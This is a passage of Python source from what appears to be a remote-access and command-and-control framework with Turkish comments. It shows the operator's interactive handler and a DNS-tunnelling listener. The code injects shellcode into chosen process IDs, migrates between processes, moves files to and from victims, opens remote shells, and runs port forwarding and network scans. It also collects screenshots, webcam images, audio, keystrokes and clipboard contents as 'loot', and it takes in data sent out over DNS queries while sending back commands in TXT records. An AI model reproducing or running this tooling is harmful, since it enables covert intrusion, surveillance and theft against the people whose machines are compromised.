                            print(
                                f"[!] Kullanım: {prefix.strip()} <PID> <local_shellcode_file>"
                            )
                            continue

                        target_pid = rest[0]
                        sc_file_path = rest[1].strip()

                        if not os.path.exists(sc_file_path):
                            print(f"[!] Shellcode dosyası bulunamadı: {sc_file_path}")
                            continue

                        with open(sc_file_path, "rb") as _f:
                            sc_bytes = _f.read()

                        b64_sc = base64.b64encode(sc_bytes).decode("utf-8")
                        print(
                            f"[*] Shellcode yükleniyor: {sc_file_path} ({len(sc_bytes)} bytes) → PID {target_pid}"
                        )

                        nt_prefix = "nt:" if use_nt else ""
                        cmd = f"inject_shellcode_b64 {target_pid} {nt_prefix}{b64_sc}"

                    except Exception as e:
                        print(f"[!] Inject hazırlık hatası: {e!s}")
                        continue

                # inject_migrate <PID> [local_shellcode_file]
                if cmd_lower.startswith("inject_migrate "):
                    try:
                        rest = cmd[len("inject_migrate ") :].strip().split(None, 1)

                        if not rest:
                            print(
                                "[!] Kullanım: inject_migrate <PID> [local_shellcode_file]"
                            )
                            continue

                        target_pid = rest[0]

                        if len(rest) == 2:
                            sc_file_path = rest[1].strip()
                            if not os.path.exists(sc_file_path):
                                print(
                                    f"[!] Shellcode dosyası bulunamadı: {sc_file_path}"
                                )
                                continue

                            with open(sc_file_path, "rb") as _f:
                                sc_bytes = _f.read()

                            b64_sc = base64.b64encode(sc_bytes).decode("utf-8")
                            print(
                                f"[*] Migration shellcode hazırlanıyor: {sc_file_path} ({len(sc_bytes)} bytes) → PID {target_pid}"
                            )
                            cmd = f"inject_migrate {target_pid} {b64_sc}"
                        else:
                            cmd = f"inject_migrate {target_pid}"

                    except Exception as e:
                        print(f"[!] inject_migrate hazırlık hatası: {e!s}")
                        continue

                # Dosya Yükleme: Yerel dosyayı uzak sisteme transfer et
                if cmd_lower.startswith("upload "):
                    try:
                        parts = cmd.split(" ", 2)
                        if len(parts) < 2:
                            print("[!] Kullanım: upload <local_path> [remote_path]")
                            continue

                        local_path = parts[1]
                        remote_path = (
                            parts[2] if len(parts) > 2 else os.path.basename(local_path)
                        )

                        if not os.path.exists(local_path):
                            print(f"[!] Dosya bulunamadı: {local_path}")
                            continue

                        file_size = os.path.getsize(local_path)
                        chunk_size = 512 * 1024  # 512 KB
                        print(
                            f"[*] Dosya yükleniyor: {local_path} -> {remote_path} ({file_size} bytes)"
                        )

                        with open(local_path, "rb") as f:
                            offset = 0
                            while offset < file_size or file_size == 0:
                                chunk_data = f.read(chunk_size)
                                if not chunk_data and file_size > 0:
                                    break

                                b64_content = base64.b64encode(chunk_data).decode(
                                    "utf-8"
                                )
                                upload_cmd = (
                                    f"upload_chunk {remote_path} {offset} {b64_content}"
                                )
                                self.send_data(upload_cmd)
                                response = self.recv_data()

                                if response and "[+]" in response:
                                    offset += len(chunk_data)
                                    if file_size > 0:
                                        print(
                                            f"\r[*] İlerleme: {offset}/{file_size} bytes ({(offset / file_size) * 100:.1f}%)",
                                            end="",
                                            flush=True,
                                        )
                                    if file_size == 0:
                                        break  # Empty file uploaded
                                else:
                                    print(
                                        f"\n[!] Yükleme hatası (offset {offset}): {response}"
                                    )
                                    break
                        if offset >= file_size:
                            print("\n[+] Dosya başarıyla yüklendi!")
                        continue

                    except Exception as e:
                        print(f"[!] Upload hazırlık hatası: {e!s}")
                        continue

                # Dosya İndirme (Chunked)
                if cmd_lower.startswith("download "):
                    try:
                        parts = cmd.split(" ", 2)
                        if len(parts) < 2:
                            print("[!] Kullanım: download <remote_path> [local_path]")
                            continue

                        remote_path = parts[1]
                        if len(parts) > 2:
                            local_path = parts[2]
                        else:
                            local_path = self._loot_save_path(
                                os.path.basename(remote_path), category="downloads"
                            )

                        self.send_data(f"file_size {remote_path}")
                        resp = self.recv_data()

                        if resp and resp.startswith("FILE_SIZE_OK:"):
                            file_size = int(resp.split(":")[1])
                            print(
                                f"[*] Dosya indiriliyor: {remote_path} -> {local_path} ({file_size} bytes)"
                            )

                            chunk_size = 512 * 1024  # 512KB
                            offset = 0

                            with open(local_path, "wb") as f:
                                while offset < file_size or file_size == 0:
                                    to_read = (
                                        min(chunk_size, file_size - offset)
                                        if file_size > 0
                                        else 0
                                    )
                                    self.send_data(
                                        f"download_chunk {remote_path} {offset} {to_read}"
                                    )
                                    chunk_resp = self.recv_data()

                                    if chunk_resp and chunk_resp.startswith(
                                        "DOWNLOAD_CHUNK_OK:"
                                    ):
                                        b64_data = chunk_resp.split(":", 1)[1]
                                        chunk_data = base64.b64decode(b64_data)
                                        f.write(chunk_data)
                                        offset += len(chunk_data)
                                        if file_size > 0:
                                            print(
                                                f"\r[*] İlerleme: {offset}/{file_size} bytes ({(offset / file_size) * 100:.1f}%)",
                                                end="",
                                                flush=True,
                                            )
                                        if file_size == 0:
                                            break
                                    else:
                                        print(
                                            f"\n[!] İndirme hatası (offset {offset}): {chunk_resp}"
                                        )
                                        break
                                if offset >= file_size:
                                    print("\n[+] Dosya başarıyla indirildi!")
                        elif resp and resp.startswith("FILE_SIZE_ERROR:"):
                            print(f"[!] Dosya boyutu alınamadı: {resp}")
                        else:
                            # Fallback if agent doesn't support file_size (Legacy download)
                            print(
                                "[*] Chunked transfer desteklenmiyor, eski yöntem deneniyor..."
                            )
                            self.send_data(cmd)
                            response = self.recv_data()
                            if response and response.startswith("DOWNLOAD_OK:"):
                                b64_data = response.split(":", 1)[1]
                                file_content = base64.b64decode(b64_data)
                                with open(local_path, "wb") as f:
                                    f.write(file_content)
                                print(
                                    f"[+] Dosya başarıyla indirildi: {local_path} ({len(file_content)} bytes)"
                                )
                            else:
                                print(f"[!] İndirme hatası: {response}")
                        continue
                    except Exception as e:
                        print(f"[!] Download hazırlık hatası: {e!s}")
                        continue

                # Port Forwarding işlemleri (Handler yakalar ve ajana gönderir)
                if cmd_lower.startswith("portfwd "):
                    if len(cmd_lower.split()) < 2:
                        print("[!] Kullanım: portfwd <add|list|del|stop>")
                        continue
                    # Ajan tarafında çalışması için sadece yönlendir
                    self.send_data(cmd)
                    response = self.recv_data()
                    print(response)
                    continue

                # Network Scanner işlemleri (Ajan tarafında çalışır)
                if cmd_lower.startswith("netscan "):
                    if len(cmd_lower.split()) < 2:
                        print("[!] Kullanım: netscan <sweep|arp|ports|quick>")
                        continue
                    print("[*] Ağ taraması başlatıldı, lütfen bekleyin...")
                    self.send_data(cmd)
                    response = self.recv_data()
                    print(response)
                    continue

                # Komutu gönder
                self.send_data(cmd)

                # Shell Modu: İnteraktif shell oturumu başlat
                if cmd_lower == "shell":
                    # Agent artık SHELL_TUNNEL:<port> yanıtı gönderiyor
                    response = self.recv_data()

                    if response and response.startswith("SHELL_TUNNEL:"):
                        try:
                            tunnel_port = int(response.split(":")[1])
                            print(
                                f"[+] Shell oturumu başlatıldı. (Tünel port: {tunnel_port})"
                            )
                            self.start_shell_mode(tunnel_port)
                            # Shell modundan dönünce C2 bağlantısı hâlâ ayakta
                            # Doğrudan chimera prompt'a dön
                        except (ValueError, IndexError) as e:
                            print(f"[!] Shell tünel portu parse hatası: {e}")
                    elif response:
                        print(response)  # Hata mesajı
                    else:
                        print("[!] Shell başlatma yanıtı alınamadı.")
                    continue

                # Normal komut cevabı bekle
                response = self.recv_data()
                if response:
                    # Dosya İndirme: İndirilen dosyayı yerel sisteme kaydet
                    if response.startswith("DOWNLOAD_OK:"):
                        try:
                            # Format: DOWNLOAD_OK:<base64>
                            b64_data = response.split(":", 1)[1]
                            file_content = base64.b64decode(b64_data)

                            # Dosya adını komuttan çıkarmaya çalış
                            # Orijinal komut: download <remote_path>
                            # Biz burada orijinal 'cmd' değişkenini kullanıyoruz ama 'cmd' overwrite edilmiş olabilir mi?
                            # Hayır, 'download' komutu upload bloğuna girmediği için 'cmd' orijinal halinde.

                            parts = cmd.split(" ")
                            if len(parts) >= 2:
                                filename = os.path.basename(parts[1])
                            else:
                                filename = f"downloaded_{int(time.time())}.bin"

                            save_path = self._loot_save_path(
                                filename, category="downloads"
                            )

                            with open(save_path, "wb") as f:
                                f.write(file_content)

                            print(
                                f"[+] Dosya başarıyla indirildi: {save_path} ({len(file_content)} bytes)"
                            )
                        except Exception as e:
                            print(f"[!] Download kaydetme hatası: {e!s}")

                    # Ekran Görüntüsü: Gelen screenshot verisini dosyaya kaydet
                    elif response.startswith("SCREENSHOT_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            img_data = base64.b64decode(b64_data)

                            # Dosya formatını belirle (BMP veya PNG)
                            if img_data[:2] == b"BM":
                                ext = "bmp"
                            else:
                                ext = "png"

                            # Timestamp ile dosya adı oluştur
                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = (
                                f"screenshot_{timestamp}_session{self.session_id}.{ext}"
                            )
                            save_path = self._loot_save_path(
                                filename, category="screenshots"
                            )

                            with open(save_path, "wb") as f:
                                f.write(img_data)

                            # Dosya boyutunu insan okunabilir formata çevir
                            size_kb = len(img_data) / 1024
                            if size_kb > 1024:
                                size_str = f"{size_kb / 1024:.2f} MB"
                            else:
                                size_str = f"{size_kb:.2f} KB"

                            print("[+] 📸 Ekran görüntüsü kaydedildi!")
                            print(f"    Dosya : {save_path}")
                            print(f"    Boyut : {size_str}")
                            print(f"    Format: {ext.upper()}")
                        except Exception as e:
                            print(f"[!] Screenshot kaydetme hatası: {e!s}")

                    # Webcam Görüntüsü
                    elif response.startswith("WEBCAM_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            img_data = base64.b64decode(b64_data)

                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = (
                                f"webcam_{timestamp}_session{self.session_id}.jpeg"
                            )
                            save_path = self._loot_save_path(filename, category="media")

                            with open(save_path, "wb") as f:
                                f.write(img_data)

                            print("[+] 📷 Webcam görüntüsü kaydedildi!")
                            print(f"    Dosya : {save_path}")
                        except Exception as e:
                            print(f"[!] Webcam kaydetme hatası: {e!s}")

                    # Ses Kaydı
                    elif response.startswith("AUDIO_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            wav_data = base64.b64decode(b64_data)

                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = f"audio_{timestamp}_session{self.session_id}.wav"
                            save_path = self._loot_save_path(filename, category="media")

                            with open(save_path, "wb") as f:
                                f.write(wav_data)

                            print("[+] 🎤 Ses kaydı kaydedildi!")
                            print(f"    Dosya : {save_path}")
                        except Exception as e:
                            print(f"[!] Ses kaydetme hatası: {e!s}")

                    # Keylogger Dökümü: Gelen logları kaydet
                    elif response.startswith("KEYLOG_DUMP:"):
                        try:
                            b64_logs = response.split(":", 1)[1]
                            logs = base64.b64decode(b64_logs).decode("utf-8")

                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = (
                                f"keylog_{timestamp}_session{self.session_id}.txt"
                            )
                            save_path = self._loot_save_path(filename, category="logs")

                            with open(save_path, "w", encoding="utf-8") as f:
                                f.write(logs)

                            print("[+] ⌨️ Keylogger dökümü alındı!")
                            print(f"    Dosya : {save_path}")
                            print(f"    Boyut : {len(logs)} karakter")
                            print("-" * 40)
                            # Ekrana da bas (kısaca)
                            lines = logs.split("\n")
                            print("\n".join(lines[:10]))  # İlk 10 satırı göster
                            if len(lines) > 10:
                                print(f"... (toplam {len(lines)} satır)")
                            print("-" * 40)

                        except Exception as e:
                            print(f"[!] Keylog kaydetme hatası: {e!s}")

                    # Clipboard Verisi: Pano içeriğini göster
                    elif response.startswith("CLIPBOARD_DATA:"):
                        try:
                            b64_content = response.split(":", 1)[1]
                            content = base64.b64decode(b64_content).decode("utf-8")

                            print("-" * 40)
                            print("[+] 📋 Pano İçeriği:")
                            print("-" * 40)
                            print(content)
                            print("-" * 40)
                        except Exception as e:
                            print(f"[!] Pano verisi okuma hatası: {e!s}")

                    else:
                        print(response)
                else:
                    print("[!] Bağlantı koptu.")
                    if shared_state.session_manager and self.session_id:
                        with shared_state.session_manager.lock:
                            if self.session_id in shared_state.session_manager.sessions:
                                del shared_state.session_manager.sessions[
                                    self.session_id
                                ]
                    self.session_id = None
                    break

            except KeyboardInterrupt:
                print("\n[*] Interaktif moddan çıkılıyor (Ctrl+C).")
                break
            except Exception as e:
                print(f"[!] Hata: {e}")
                break


# ============================================================
# DNS Tünel Handler
# ============================================================


class DNSChannelHandler:
    """DNS tünelleme iletişim kanalı handler'ı.

    Agent'ın DNS sorguları üzerinden gönderdiği verileri alır
    ve DNS TXT kayıtları ile komut gönderir.

    UDP port 53 üzerinde dinler (root yetkisi gerekebilir).

    Args:
        options: Handler seçenekleri (LHOST, DNS_PORT vb.)
    """

    def __init__(self, options: dict[str, Any]):
        self.lhost = options.get("LHOST", "0.0.0.0")
        self.dns_port = int(options.get("DNS_PORT", 53))
        self.running = False
        self.sock = None
        self._sessions = {}  # session_hash -> {"addr", "data_buffer", "pending_cmd"}
        self._pending_response = None
        self._lock = threading.Lock()

    def _build_dns_response(self, query_data: bytes, txt_value: str) -> bytes:
        """DNS TXT cevap paketi oluşturur.

        Args:
            query_data: Orijinal DNS sorgu paketi (header + question kopyalanır).
            txt_value: TXT kaydına yazılacak değer.

        Returns:
            bytes: DNS cevap paketi.
        """
        if len(query_data) < 12:
            return b""

        # Transaction ID'yi koru, flags = response + authoritative
        txn_id = query_data[:2]
        flags = struct.pack(">H", 0x8400)  # QR=1, AA=1

        # Question section'ı bul
        pos = 12
        while pos < len(query_data) and query_data[pos] != 0:
            label_len = query_data[pos]
            if label_len & 0xC0 == 0xC0:
                pos += 2
                break
            pos += 1 + label_len
        else:
            pos += 1
        pos += 4  # QTYPE + QCLASS

        question_section = query_data[12:pos]

        # Header: QDCOUNT=1, ANCOUNT=1
        header = txn_id + flags + struct.pack(">HHHH", 1, 1, 0, 0)

        # Answer: pointer to question name + TXT record
        txt_bytes = txt_value.encode("utf-8")
        answer = (
            b"\xc0\x0c"  # Name pointer to question
            + struct.pack(">HH", 16, 1)  # TYPE=TXT, CLASS=IN
            + struct.pack(">I", 60)  # TTL=60
            + struct.pack(">H", len(txt_bytes) + 1)  # RDLENGTH
            + struct.pack("B", len(txt_bytes))  # TXT length byte
            + txt_bytes
        )

        return header + question_section + answer

    def _parse_query_name(self, data: bytes) -> str:
        """DNS sorgu paketinden domain adını çıkarır."""
        if len(data) < 13:
            return ""
        pos = 12
        labels = []
        while pos < len(data) and data[pos] != 0:
            label_len = data[pos]
            if label_len & 0xC0 == 0xC0:
                break
            pos += 1
            labels.append(data[pos : pos + label_len].decode("ascii", errors="ignore"))
            pos += label_len
        return ".".join(labels)

    def start(self):
        """DNS handler'ı başlatır (UDP port 53)."""
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.sock.bind((self.lhost, self.dns_port))
            self.sock.settimeout(1.0)
            self.running = True

            print(f"[*] DNS Handler dinleniyor: {self.lhost}:{self.dns_port}")

            while self.running:
                try:
                    data, addr = self.sock.recvfrom(4096)
                    if not data:
                        continue

                    qname = self._parse_query_name(data)
                    if not qname:
                        continue

                    # Kayıt sorgusu: reg.<hash>.<domain>
                    if qname.startswith("reg."):
                        response = self._build_dns_response(data, "OK")
                        self.sock.sendto(response, addr)
                        parts = qname.split(".")
                        if len(parts) >= 3:
                            session_hash = parts[1]
                            with self._lock:
                                self._sessions[session_hash] = {
                                    "addr": addr,
                                    "data_buffer": {},
                                    "pending_cmd": None,
                                }
                            print(
                                f"[+] DNS Agent kaydı: {session_hash} ({addr[0]}:{addr[1]})"
                            )

                    # Polling sorgusu: poll.<domain>
                    elif qname.startswith("poll."):
                        response_txt = "END"
                        with self._lock:
                            if self._pending_response:
                                import base64

                                encoded = base64.b64encode(
                                    self._pending_response.encode("utf-8")
                                ).decode("utf-8")
                                response_txt = f"COMPLETE:{encoded}"
                                self._pending_response = None

                        response = self._build_dns_response(data, response_txt)
                        self.sock.sendto(response, addr)

                    # Veri sorgusu: <encoded>.<seq_info>.<domain>
                    elif any(
                        qname.split(".")[-2].startswith("s")
                        and "t" in qname.split(".")[-2]
                        for _ in [1]
                        if len(qname.split(".")) >= 3
                    ):
                        parts = qname.split(".")
                        # seq_info parsing: s<idx>t<total>
                        seq_info = parts[-2] if len(parts) >= 3 else ""
                        try:
                            s_pos = seq_info.index("s")
                            t_pos = seq_info.index("t")
                            seq_idx = int(seq_info[s_pos + 1 : t_pos])
                            seq_total = int(seq_info[t_pos + 1 :])

                            # Data labels (seq ve domain hariç)
                            data_labels = ".".join(parts[:-2])

                            with self._lock:
                                for session in self._sessions.values():
                                    if session["addr"] == addr or True:
                                        session["data_buffer"][seq_idx] = data_labels
                                        # Tüm parçalar geldiyse birleştir
                                        if len(session["data_buffer"]) == seq_total:
                                            import base64

                                            full_encoded = "".join(
                                                session["data_buffer"][i]
                                                for i in range(seq_total)
                                            )
                                            try:
                                                padding = (
                                                    8 - len(full_encoded) % 8
                                                ) % 8
                                                decoded = base64.b32decode(
                                                    full_encoded.upper() + "=" * padding
                                                ).decode("utf-8")
                                                print(
                                                    f"[+] DNS Veri alındı: {decoded[:80]}..."
                                                )
                                            except Exception:
                                                pass
                                            session["data_buffer"] = {}
                                        break
                        except (ValueError, IndexError):
                            pass

                        # ACK gönder
                        response = self._build_dns_response(data, "OK")
                        self.sock.sendto(response, addr)

                    else:
                        # Bilinmeyen sorgu — boş cevap
                        response = self._build_dns_response(data, "")
                        self.sock.sendto(response, addr)

                except TimeoutError:
                    continue
                except Exception as e:
                    if self.running:
                        print(f"[!] DNS Handler hatası: {e}")

        except PermissionError:
            print("[!] DNS Handler: Port 53 için root/admin yetkisi gerekiyor.")
            print("[*] İpucu: sudo ile çalıştırın veya DNS_PORT değerini değiştirin.")
        except Exception as e:
            print(f"[!] DNS Handler başlatma hatası: {e}")
        finally:
            self.stop()

    def send_command(self, command: str):
        """Agent'a gönderilecek komutu kuyruğa ekler.

        Komut, agent'ın bir sonraki poll sorgusunda TXT kaydı olarak döner.
        """
        with self._lock:
            self._pending_response = command

    def stop(self):
        """DNS Handler'ı durdurur."""
        self.running = False
        if self.sock:
            with contextlib.suppress(Exception):
                self.sock.close()
            self.sock = None
